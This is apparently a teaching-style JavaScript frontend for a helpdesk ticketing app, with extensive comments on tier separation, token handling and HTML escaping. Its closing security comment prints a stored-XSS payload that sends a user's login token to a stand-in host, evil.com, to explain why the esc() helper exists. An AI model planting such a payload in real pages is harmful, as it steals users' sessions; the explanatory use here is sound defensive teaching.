// =====================================================================
//  TIER 1 : FRONTEND
// =====================================================================
//  This file renders screens and collects what the user types.
//  It contains NO business rules.
//
//  It does not know that CRITICAL means 4 hours.
//  It does not decide who may see which ticket.
//  It does not decide whether a status change is allowed.
//
//  It hides the status dropdown from non-agents, but that is a
//  COURTESY, not security. Anyone can open devtools and un-hide it.
//  The backend rejects the request anyway - that is the real control.
//
//  RULE OF THUMB: if removing a line here would let someone do
//  something they should not, the rule is in the wrong tier.
// =====================================================================


// The one place the backend address appears. Change it here if your
// backend runs on a different port.
const API = 'http://localhost:3000/api';


// ---------------------------------------------------------------------
//  Application state - three variables, that is all
// ---------------------------------------------------------------------
//  localStorage survives a page reload and a browser restart, which is
//  why the user is not signed out every time they refresh.
//  (sessionStorage would clear when the tab closes.)
let token    = localStorage.getItem('hd_token');
let me       = null;   // the signed-in user, filled in after login
let selected = null;   // which ticket is open in the detail pane
let agents   = [];     // cached agent list, for the assignee dropdown

// Tiny helper so we write $('login-form') instead of
// document.getElementById('login-form') forty times.
const $ = id => document.getElementById(id);


// =====================================================================
//  THE ONLY FUNCTION THAT TALKS TO THE BACKEND
// =====================================================================
//  Everything goes through here. That means token handling, error
//  handling and expiry handling are written once instead of in every
//  single call site.
//
//  If you later need to add a header, a retry, or a loading spinner,
//  there is exactly one place to change.
// =====================================================================
async function api(path, options = {}) {
  const res = await fetch(API + path, {
    ...options,
    headers: {
      'Content-Type': 'application/json',
      // Attach the token if we have one. This is what the backend's
      // auth.required middleware reads.
      ...(token ? { Authorization: 'Bearer ' + token } : {}),
      ...(options.headers || {})
    }
  });

  // 204 No Content has an empty body, so calling .json() would throw.
  // Read the body BEFORE deciding what to do with a 401, so we can
  // show the backend's own message rather than a guess.
  const data = res.status === 204 ? null : await res.json();

  // 401 means the token is missing or expired. Handling it centrally
  // means a session that expires mid-use sends the user cleanly back
  // to the login screen instead of showing a broken page.
  //
  // The login route is excluded: a 401 there means wrong credentials,
  // not an expired session, and signing the user out would be absurd
  // since they are not signed in yet.
  if (res.status === 401 && !path.startsWith('/auth/login')) {
    signOut();
    throw new Error((data && data.error) || 'Your session has expired');
  }

  // fetch does NOT throw on 400 or 500 - it only throws if the network
  // itself failed. So we check res.ok ourselves and throw, which lets
  // every caller use a plain try/catch.
  if (!res.ok) throw new Error((data && data.error) || 'Request failed');

  return data;
}


// =====================================================================
//  SIGN IN / SIGN OUT
// =====================================================================

$('login-form').addEventListener('submit', async e => {
  // Without this the browser does a full page reload on submit,
  // throwing away our JavaScript state.
  e.preventDefault();

  $('login-error').textContent = '';

  try {
    const out = await api('/auth/login', {
      method: 'POST',
      body: JSON.stringify({
        email:    $('login-email').value,
        password: $('login-password').value
      })
    });

    token = out.token;
    localStorage.setItem('hd_token', token);   // so a reload keeps us in
    me = out.user;
    start();

  } catch (err) {
    // The message comes from the backend, which deliberately says
    // "Incorrect email or password" without revealing which was wrong.
    $('login-error').textContent = err.message;
  }
});

// --- switch between the sign-in card and the create-account card ---
$('show-register').addEventListener('click', () => {
  $('login-card').hidden    = true;
  $('register-card').hidden = false;
});

$('show-login').addEventListener('click', () => {
  $('register-card').hidden = true;
  $('login-card').hidden    = false;
});

// --- create an account, then sign straight in ---
// Note this calls /auth/register, which ALWAYS creates a regular user.
// There is no way to make yourself an agent from here, by design.
$('register-form').addEventListener('submit', async e => {
  e.preventDefault();
  $('reg-error').textContent = '';

  try {
    const out = await api('/auth/register', {
      method: 'POST',
      body: JSON.stringify({
        name:       $('reg-name').value,
        email:      $('reg-email').value,
        password:   $('reg-password').value,
        department: $('reg-department').value
      })
    });

    // The backend returns a token with the new account, so there is no
    // need to make the user log in again straight after signing up.
    token = out.token;
    localStorage.setItem('hd_token', token);
    me = out.user;

    $('register-form').reset();
    $('register-card').hidden = true;
    $('login-card').hidden    = false;
    start();

  } catch (err) {
    $('reg-error').textContent = err.message;
  }
});

$('logout-btn').addEventListener('click', signOut);

function signOut() {
  token = null;
  me    = null;
  localStorage.removeItem('hd_token');
  // The modal lives outside #app-view, so hiding the app view alone
  // would leave it floating over the login screen.
  $('new-modal').hidden    = true;
  $('member-modal').hidden = true;
  $('app-view').hidden     = true;
  $('login-view').hidden = false;
}


// =====================================================================
//  STARTUP
// =====================================================================

// Called once the user is known. Swaps screens and loads data.
async function start() {
  $('login-view').hidden = true;
  $('app-view').hidden   = false;

  $('who-name').textContent = me.name;
  $('who-role').textContent = me.role === 'agent' ? 'Support agent' : 'Employee';

  // Only agents may add members, so only they see the button.
  $('member-btn').hidden = me.role !== 'agent';

  // Fetch the agent list once, for the assignee dropdown. Regular
  // users are not allowed this endpoint and do not need it.
  if (me.role === 'agent') {
    try { agents = await api('/users/agents'); } catch (_) { agents = []; }
  }

  // Promise.all runs both requests at the same time rather than one
  // after the other, so the screen fills in roughly half the time.
  await Promise.all([loadStats(), loadTickets()]);
}

// Runs on page load. If a token is already in localStorage we ask the
// backend who it belongs to, instead of forcing another login.
async function boot() {
  if (!token) return;                 // never signed in - show login
  try {
    me = await api('/auth/me');
    await start();
  } catch (_) {
    signOut();                        // token was stale or invalid
  }
}


// =====================================================================
//  DASHBOARD
// =====================================================================
//  Note how little this does: the backend has already counted
//  everything. The frontend just prints the numbers it was given.
// =====================================================================
async function loadStats() {
  const s = await api('/stats');

  $('stats').innerHTML = [
    ['Open',           s.open],
    ['In progress',    s.in_progress],
    ['Closed',         s.closed],
    ['SLA breached',   s.breached],
    ['Avg resolution', s.avg_hours ? s.avg_hours + ' h' : '—']
  ].map(([label, n]) =>
    `<div class="stat"><div class="l">${label}</div><div class="n">${n}</div></div>`
  ).join('');
}


// =====================================================================
//  TICKET LIST
// =====================================================================
async function loadTickets() {
  // URLSearchParams builds "?status=OPEN&priority=HIGH" correctly,
  // including escaping. Safer than joining strings by hand.
  const q = new URLSearchParams();
  if ($('filter-status').value)   q.set('status',   $('filter-status').value);
  if ($('filter-priority').value) q.set('priority', $('filter-priority').value);

  // We do NOT send who we are - the backend reads that from the token.
  // So a user physically cannot request another user's tickets.
  const tickets = await api('/tickets?' + q);

  const list = $('ticket-list');

  if (tickets.length === 0) {
    list.innerHTML = '<p class="muted">No tickets match those filters.</p>';
    return;
  }

  list.innerHTML = tickets.map(t => `
    <div class="ticket p-${t.priority} ${t.id === selected ? 'on' : ''}"
         data-id="${t.id}">
      <div class="t">#${t.id} &middot; ${esc(t.title)}</div>
      <div class="m">
        <span>${t.category}</span>
        <span>${t.priority}</span>
        <span>${t.status.replace('_', ' ')}</span>
        <span>${esc(t.raised_by_name)}</span>
        ${t.sla_breached ? '<span class="badge breach">SLA breached</span>' : ''}
      </div>
    </div>`).join('');

  // The HTML above was built as a string, so onclick attributes inside
  // it would not be wired up. We attach the listeners afterwards.
  // data-id carries the ticket id; it arrives as a string, hence Number().
  list.querySelectorAll('.ticket').forEach(el =>
    el.addEventListener('click', () => openTicket(Number(el.dataset.id))));
}

// Re-fetch whenever a filter changes. The filtering happens in SQL on
// the server, not in JavaScript here - which is why it would still be
// fast with fifty thousand tickets.
$('filter-status').addEventListener('change', loadTickets);
$('filter-priority').addEventListener('change', loadTickets);


// =====================================================================
//  TICKET DETAIL
// =====================================================================
async function openTicket(id) {
  selected = id;

  // One request returns the ticket AND its comments nested inside.
  const t = await api('/tickets/' + id);

  const isAgent = me.role === 'agent';

  $('detail').innerHTML = `
    <h2>#${t.id} &middot; ${esc(t.title)}</h2>

    <div class="m muted small">
      ${t.category} &middot; raised by ${esc(t.raised_by_name)} &middot;
      due ${new Date(t.sla_due_at).toLocaleString()}
      ${t.assigned_to_name
          ? '&middot; assigned to ' + esc(t.assigned_to_name)
          : '&middot; unassigned'}
    </div>

    <p style="margin-top:14px">${esc(t.description)}</p>

    ${isAgent ? `
      <label for="d-status">Status</label>
      <select id="d-status">
        ${['OPEN','IN_PROGRESS','RESOLVED','CLOSED'].map(s =>
          `<option value="${s}" ${s === t.status ? 'selected' : ''}>
             ${s.replace('_',' ')}
           </option>`).join('')}
      </select>

      <label for="d-assignee">Assigned to</label>
      <select id="d-assignee">
        <option value="">Unassigned</option>
        ${agents.map(a =>
          `<option value="${a.id}" ${a.id === t.assigned_to ? 'selected' : ''}>
             ${esc(a.name)}
           </option>`).join('')}
      </select>

      <div class="row" style="justify-content:flex-start;margin-top:14px">
        ${t.status === 'OPEN'
          ? '<button class="ghost" id="d-start">Start work</button>' : ''}
        ${t.status === 'OPEN' || t.status === 'IN_PROGRESS'
          ? '<button id="d-resolve">Resolve</button>' : ''}
        ${t.status === 'RESOLVED'
          ? '<button id="d-close">Close ticket</button>' : ''}
        ${t.status === 'CLOSED'
          ? '<button class="ghost" id="d-reopen">Reopen</button>' : ''}
      </div>`
    : `<p class="muted small">Status: ${t.status.replace('_',' ')}</p>`}

    <div class="thread">
      ${t.comments.length === 0 ? '<p class="muted small">No replies yet.</p>' : ''}
      ${t.comments.map(c => `
        <div class="comment">
          <div class="a">
            ${esc(c.author_name)} (${c.author_role}) &middot;
            ${new Date(c.created_at).toLocaleString()}
          </div>
          <div>${esc(c.body)}</div>
        </div>`).join('')}
    </div>

    <label for="d-reply">Add a reply</label>
    <textarea id="d-reply" rows="3"></textarea>
    <p class="error" id="d-error" role="alert"></p>
    <div class="row"><button id="d-send">Send reply</button></div>
  `;

  // The dropdown only exists for agents, so only wire it up for them.
  // Again: this is convenience. A non-agent who forced the request
  // would still get 403 from the backend.
  // One helper for every agent control, since they all do the same
  // thing: PATCH the ticket, then repaint whatever the change affected.
  async function patchTicket(changes) {
    await api('/tickets/' + id, {
      method: 'PATCH',
      body: JSON.stringify(changes)
    });
    await Promise.all([loadStats(), loadTickets()]);
    openTicket(id);                  // redraw so the buttons match the new status
  }

  if (isAgent) {
    $('d-status').addEventListener('change',
      e => patchTicket({ status: e.target.value }));

    // An empty value means "unassign", which the backend turns into
    // NULL. That is why server.js checks `!== undefined` rather than
    // truthiness on this field.
    $('d-assignee').addEventListener('change',
      e => patchTicket({ assigned_to: e.target.value ? Number(e.target.value) : null }));

    // The buttons are just shortcuts for the common status moves, so
    // an agent does not have to go hunting in the dropdown.
    // Each only exists when it makes sense, so we check before binding.
    const bind = (elId, changes) => {
      const el = $(elId);
      if (el) el.addEventListener('click', () => patchTicket(changes));
    };

    bind('d-start',   { status: 'IN_PROGRESS' });
    bind('d-resolve', { status: 'RESOLVED'    });   // backend stamps resolved_at
    bind('d-close',   { status: 'CLOSED'      });
    bind('d-reopen',  { status: 'OPEN'        });
  }

  $('d-send').addEventListener('click', async () => {
    const body = $('d-reply').value.trim();
    if (!body) { $('d-error').textContent = 'Write something first'; return; }

    $('d-error').textContent = '';
    await api(`/tickets/${id}/comments`, {
      method: 'POST',
      body: JSON.stringify({ body })
    });
    openTicket(id);                    // simplest way to show the new reply
  });

  loadTickets();                       // repaint so this row shows as selected
}


// =====================================================================
//  ADD A TEAM MEMBER  (agents only)
// =====================================================================
//  This posts to /api/users, which - unlike self-registration - is
//  allowed to create an agent. The button is hidden from employees,
//  and auth.agentOnly on the backend is what actually enforces it.
// =====================================================================
$('member-btn').addEventListener('click',   () => { $('member-modal').hidden = false; });
$('mb-cancel').addEventListener('click',    () => { $('member-modal').hidden = true;  });

$('member-form').addEventListener('submit', async e => {
  e.preventDefault();
  $('mb-error').textContent = '';

  try {
    const created = await api('/users', {
      method: 'POST',
      body: JSON.stringify({
        name:       $('mb-name').value,
        email:      $('mb-email').value,
        password:   $('mb-password').value,
        department: $('mb-department').value,
        role:       $('mb-role').value
      })
    });

    $('member-modal').hidden = true;
    $('member-form').reset();

    // A new agent must appear in the assignee dropdown straight away,
    // so refresh the cached list rather than waiting for a reload.
    if (created.role === 'agent') agents = await api('/users/agents');

    alert(`${created.name} added as ${created.role === 'agent' ? 'a support agent' : 'an employee'}.`);

  } catch (err) {
    $('mb-error').textContent = err.message;
  }
});


// =====================================================================
//  RAISE A TICKET
// =====================================================================
$('new-btn').addEventListener('click',    () => { $('new-modal').hidden = false; });
$('nt-cancel').addEventListener('click',  () => { $('new-modal').hidden = true;  });

$('new-form').addEventListener('submit', async e => {
  e.preventDefault();
  $('nt-error').textContent = '';

  try {
    // Four fields. That is everything the browser gets to decide.
    // The backend adds who raised it, the status, and the deadline.
    const t = await api('/tickets', {
      method: 'POST',
      body: JSON.stringify({
        title:       $('nt-title').value,
        description: $('nt-description').value,
        category:    $('nt-category').value,
        priority:    $('nt-priority').value
      })
    });

    $('new-modal').hidden = true;
    $('new-form').reset();

    await Promise.all([loadStats(), loadTickets()]);
    openTicket(t.id);                  // jump straight to the new ticket

  } catch (err) {
    // Shows the backend's own validation message, e.g.
    // "Give the ticket a title of at least 5 characters"
    $('nt-error').textContent = err.message;
  }
});


// =====================================================================
//  SECURITY HELPER
// =====================================================================
//  We build HTML with template strings, so any user text goes straight
//  into the page. If someone titled a ticket:
//
//      <img src=x onerror="fetch('http://evil.com?t='+localStorage.hd_token)">
//
//  ...then every colleague who opened the ticket list would hand over
//  their login token. That attack is called stored XSS.
//
//  Escaping turns < into &lt; so the browser prints the text instead
//  of running it.
//
//  Call esc() on EVERY piece of user-supplied text. Values the backend
//  controls (status, priority) do not need it, because the database
//  CHECK constraints already restrict them to a fixed list.
// =====================================================================
function esc(s) {
  return String(s).replace(/[&<>"']/g, c => ({
    '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;'
  }[c]));
}


// Start the application.
boot();
